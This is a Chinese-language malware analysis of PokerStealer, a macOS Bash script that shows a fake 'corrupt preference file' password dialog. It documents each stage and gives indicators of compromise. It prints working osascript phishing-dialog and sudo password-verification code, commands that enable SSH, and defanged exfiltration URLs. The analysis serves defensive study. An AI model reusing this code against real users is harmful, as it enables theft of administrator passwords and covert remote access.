# [sample] PokerStealer 伪造「偏好设置文件损坏」触发 osascript 假密码框与持久化提权脚本剖析

* **攻击类型**：密码框诱导 · 伪造系统配置损坏恐吓、个性化用户名 `osascript` 原生系统假密码框循环逼密、管理员口令验证与 SSH/主机信息外传
* **活跃时间与地区**：Objective-See 公开归档早期经典原型 · 面向 macOS 桌面用户（与 ModStealer、盗版激活器同源分发）
* **涉事软件与样本**：恶意 Bash 脚本 `PokerStealer (CorPref)/Pokerstealer.sh`（明文脚本正文 `7,587` 字节，归档压缩包 `PokerStealer (CorPref).zip` 体积 `3,317` 字节，另含 `245` 字节 `readme.txt`）；恶意家族 `PokerStealer`；外传与探测端点 `hxxp://psidude[.]com/mailer/mail[.]php` 与 `hxxp://ipid[.]shat[.]net/iponly/`；核心载荷 SHA-256 `2cbb404c723382af5075054756456ec1a6792f2c2da425781920b21e8d2afddf`，归档 SHA-256 `6947750b3c84a933d88d9ef794494b47a6fd3dfe2c8c9cc0c5e27d10a2d6e400`，样本总库路径 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/PokerStealer_2cbb404c7233_PokerStealer (CorPref).zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/PokerStealer_2cbb404c723382af.sh`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：盗版激活器或脚本载体投递执行

* **行为序列与强迫交互**：
  1. 攻击者将 `Pokerstealer.sh` 打包分发（常伴随盗版软件激活器 wrapper 或引导用户手动执行脚本），在普通用户权限下运行入口脚本。
  2. 脚本在后台提前获取当前登录用户名变量 `${the_username}` 及图标变量 `${the_icon}`，为后续个性化系统恐吓弹窗做准备。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：伪造系统偏好设置损坏恐吓并唤起 `System Events` 密码框

* **行为序列与强迫交互**：
  1. 脚本中的 `request_password()` 函数调用 `osascript -l AppleScript` 激活 `System Events`（`tell application "System Events"` + `activate`），将弹窗置于所有窗口最前方，冒充 macOS 系统维护进程。
  2. 对话框标题固定为 `Password`，采用单按钮 `{ "OK" }`（无取消按钮）与 `with hidden answer` 密码掩码输入框，并在提示正文中动态嵌入受害者本机用户名 `${the_username}`，谎称系统检测到偏好设置文件损坏必须立即输入管理员口令进行修复。
* **真实诱骗原话 / 界面文案**：

> **【osascript 假系统密码框逐字原话（实测明文脚本提取）】**
> * 弹窗标题：`"Password"`
> * 主体文案：`"A corrupt preference file has been detected and must be repaired. Enter the password for the user account ${the_username} to continue:"`（“检测到偏好设置文件已损坏且必须修复。请输入用户账户 ${the_username} 的密码以继续：”）
> * 确认按钮：`"OK"`

![阶段 2 实景（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：放行前置 System Events 自动化授权后，恶意脚本弹出标题为 `Password`、附带警示/安全徽标且仅保留单按钮 `OK` 的假系统修复密码框（正文中动态嵌入当前系统用户名 `analyst`）](../../../../assets/samples/macos/2cbb404c7233_sequoia_ai_step2.png)

#### 阶段 3：本地管理员口令实时核验与报错无限递归重弹

* **行为序列与强迫交互**：
  1. 用户点击 `OK` 后，脚本不盲信输入内容，而是通过 `test_password()` 先执行 `sudo -k` 清空凭据缓存，再调用 `osascript` 执行 `do shell script "id -u" user name "${the_username}" password "${the_password}" with administrator privileges`；在 `test_sudo()` 中亦采用 `echo "${the_password}" | sudo -S touch .saywhat 2>/dev/null &` 配合 `sleep 2` 与 `stat -xt "%H%M" .saywhat` 比对时间戳来验证口令在 `sudo` 下的有效性（规避对 TTY 交互的依赖）。
  2. 若校验返回的 UID 不为 `0`（口令输入错误或留空），脚本立即弹出错误提示对话框，点击 `OK` 后无限递归调用 `request_password()` 再次索要密码，迫使受害者交出真实管理员开机口令。
* **真实诱骗原话 / 界面文案**：

> **【口令校验失败重弹逐字原话（实测明文脚本提取）】**
> * `"Incorrect password. Click Ok to try again."`（“密码不正确。请点击“好”重试。”）

![阶段 3 实景 1（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：输入错误口令 `wrong123` 提交后，`with administrator privileges` 验证返回 `-60005` 错误，立即弹出单按钮错误提示 `Incorrect password. Click Ok to try again.`](../../../../assets/samples/macos/2cbb404c7233_sequoia_ai_step3.png)

![阶段 3 实景 2（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：点击 `OK` 后，脚本递归回跳 `request_password()` 在原位重新弹出完全相同的 `Password` 假系统索密框，形成强制重输死循环](../../../../assets/samples/macos/2cbb404c7233_sequoia_ai_step4.png)

#### 阶段 4：SSH 服务开启、账户属性枚举与主机信息外传

* **行为序列与强迫交互**：
  1. 验证通过并置位 `root_access="true"` 后，脚本执行 `dscl . -list /Users authentication_authority` 枚举系统用户认证属性，并借 `sudo /bin/launchctl load -w /System/Library/LaunchDaemons/ssh.plist` 强制加载开启 SSH 远程登录守护进程。
  2. 脚本通过 `curl` 访问 `hxxp://ipid[.]shat[.]net/iponly/` 获取受害主机公网 IP，并将收集到的主机信息封装至 `${the_message}` 变量后向 `hxxp://psidude[.]com/mailer/mail[.]php` 发起 HTTP POST 外传。
  3. 关联 `PokerStealer` 家族同源档案亦报告该序列脚本在提权后用于读取 `1Password` 钥匙串及系统凭据并经 PHP Mailer 外发（该部分尾部实现未在本地节选字节中展开）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **明文 Bash 假密码框与验证核心代码（`Pokerstealer.sh` 实测提取）**：
  ```bash
  # 1. 个性化用户名恐吓提示 + System Events 隐藏应答密码框
  local blahblah="A corrupt preference file has been detected and must be repaired."
  osascript -l AppleScript -e "tell application \"System Events\"" -e "activate" \
    -e "display dialog \"${blahblah} Enter the password for the user account ${the_username} to continue:\" with icon ${the_icon} with title \"Password\" default answer \"\" with hidden answer buttons {\"OK\"} default button \"OK\""

  # 2. 清除 sudo 缓存并利用 AppleScript 管理员权限执行 id -u 验证口令真伪
  sudo -k
  osascript -l AppleScript -e "do shell script \"id -u\" user name \"${the_username}\" password \"${the_password}\" with administrator privileges"
  # 若 [ "${the_uid}" == "0" ] 则置 root_access="true"，否则弹窗报错并递归回到 request_password()
  # display dialog "Incorrect password. Click Ok to try again." buttons {"OK"} default button "OK"

  # 3. 后台非 TTY sudo 有效性时间戳比对校验
  echo "${the_password}" | sudo -S touch .saywhat 2>/dev/null &
  sleep 2
  stat -xt "%H%M" .saywhat | grep Access | cut -d ' ' -f 2
  ```
* **提权持久化与外传命令行指纹**：
  * 账户枚举：`dscl . -list /Users authentication_authority`
  * SSH 守护进程激活：`sudo /bin/launchctl load -w /System/Library/LaunchDaemons/ssh.plist`
  * 外网 IP 探测与 POST 外传：`hxxp://ipid[.]shat[.]net/iponly/`、`hxxp://psidude[.]com/mailer/mail[.]php`（以 `${the_message}` 等变量 POST 提交）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：本篇为基于本地 Objective-See 归档实样整理的独立逆向剖析档案，未附外部网页报告链接。
* **真实下载样本**：
  * 核心脚本 SHA-256：`2cbb404c723382af5075054756456ec1a6792f2c2da425781920b21e8d2afddf`（归档 ZIP SHA-256：`6947750b3c84a933d88d9ef794494b47a6fd3dfe2c8c9cc0c5e27d10a2d6e400`）
  * 本地样本总库路径：
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/PokerStealer_2cbb404c7233_PokerStealer (CorPref).zip`
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/PokerStealer_2cbb404c723382af.sh`
